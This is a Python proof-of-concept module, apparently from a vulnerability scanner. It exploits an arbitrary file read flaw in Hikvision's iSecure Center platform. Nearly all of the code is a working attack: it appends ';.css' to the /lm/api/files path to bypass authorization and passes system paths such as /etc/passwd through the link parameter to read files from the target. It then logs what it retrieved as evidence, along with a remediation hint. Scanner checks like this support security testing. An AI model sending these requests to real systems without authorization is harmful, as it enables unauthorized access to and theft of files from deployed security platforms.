"""海康威视 iSecure Center 综合安防管理平台 任意文件读取漏洞 POC

漏洞说明:
    海康威视 iSecure Center 综合安防管理平台的 /lm/api/files;.css 接口
    存在任意文件读取漏洞，攻击者可通过 link 参数读取系统任意文件。

参考:
    - eeeeeeeeee-code/POC: wpoc/海康威视/海康威视-综合安防管理平台-files-文件读取.md
"""

from modules.poc.base import BasePOC
from utils.logger import ScanResult


class HikvisioniSecureFilereadPOC(BasePOC):
    tags = ["hikvision"]
    name = "海康威视 iSecure Center 任意文件读取"
    severity = "high"
    category = "文件读取"
    poc_id = "HikvisioniSecureFileread"

    # 目标文件及验证特征（Linux 系统）
    TARGET_FILES = [
        ("/etc/passwd", "root:"),
        ("/etc/hosts", "127.0.0.1"),
    ]

    async def check(self):
        for target_file, indicator in self.TARGET_FILES:
            # 使用 ;.css 绕过权限校验
            url = self._build_url(f"/lm/api/files;.css?link={target_file}")

            resp = await self.http.get(url)
            if not resp or resp.get("status") != 200:
                continue

            text = resp.get("text", "")

            # 验证：响应包含目标文件特征
            if indicator in text and len(text) < 5000:
                # 排除 HTML 页面误报
                if "<html" not in text.lower() and "<script" not in text.lower():
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=self.severity,
                        target=url,
                        detail=f"海康威视 iSecure Center /lm/api/files;.css 接口存在任意文件读取漏洞，"
                               f"成功读取 {target_file}",
                        evidence=f"响应包含特征 '{indicator}'，内容前 200 字符:\n{text[:200]}",
                        solution="升级海康威视 iSecure Center 至官方安全版本；限制 /lm/api/files 接口访问。",
                        references=["https://github.com/eeeeeeeeee-code/POC"],
                    ))
                    return True

        return None